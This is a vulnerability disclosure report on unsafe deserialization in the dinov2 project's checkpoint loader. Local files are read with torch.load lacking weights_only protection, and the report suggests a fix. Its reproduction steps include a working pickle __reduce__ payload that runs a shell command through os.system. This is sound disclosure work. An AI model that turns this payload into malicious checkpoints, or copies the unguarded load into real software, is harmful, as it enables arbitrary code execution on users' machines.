# Title
Unsafe Deserialization (CWE-502) in facebookresearch/dinov2 — Inconsistent weights_only Protection

# Product
Open Source — https://github.com/facebookresearch/dinov2

# Description
The `dinov2/utils/utils.py` file in facebookresearch/dinov2 has an inconsistent security fix: the URL-based checkpoint loading path conditionally sets `weights_only=True` (for PyTorch >= 2.1), but the local file path uses `torch.load()` without any `weights_only` protection.

This shows the developers were aware of the deserialization risk but missed the local file path, leaving users vulnerable when loading checkpoints from local disk.

Same vulnerability class as ZDI-26-907/908 (Detectron2, CVSS 7.8).

## Vulnerable Code
File: `dinov2/utils/utils.py`, function `load_pretrained_weights()`

```python
def load_pretrained_weights(model, pretrained_weights, checkpoint_key):
    if urlparse(pretrained_weights).scheme:  # URL path
        kwargs = {}
        if torch.__version__ >= (2, 1):
            kwargs["weights_only"] = True  # ← PROTECTED
        state_dict = torch.hub.load_state_dict_from_url(pretrained_weights, map_location="cpu", **kwargs)
    else:
        # Local file path — NO weights_only protection:
        state_dict = torch.load(pretrained_weights, map_location="cpu")  # ← VULNERABLE
```

## Impact
A user loading a checkpoint from a local file (which is the most common use case — downloading a .pth file and loading it) gets no deserialization protection. A malicious checkpoint executes arbitrary code.

The inconsistency between the URL and local branches indicates an incomplete security remediation.

## Steps to Reproduce

1. Create a malicious checkpoint:
```python
import torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("echo VULNERABLE > /tmp/pwned",))

torch.save({"teacher": Payload()}, "malicious_dinov2.pth")
```

2. A victim loads it:
```python
from dinov2.utils.utils import load_pretrained_weights
load_pretrained_weights(model, "malicious_dinov2.pth", "teacher")
# → arbitrary code execution
```

## Suggested Fix
```python
state_dict = torch.load(pretrained_weights, map_location="cpu", weights_only=True)
```

## References
- ZDI-26-908 (Detectron2, same class): https://www.zerodayinitiative.com/advisories/ZDI-26-908/
- CWE-502: https://cwe.mitre.org/data/definitions/502.html
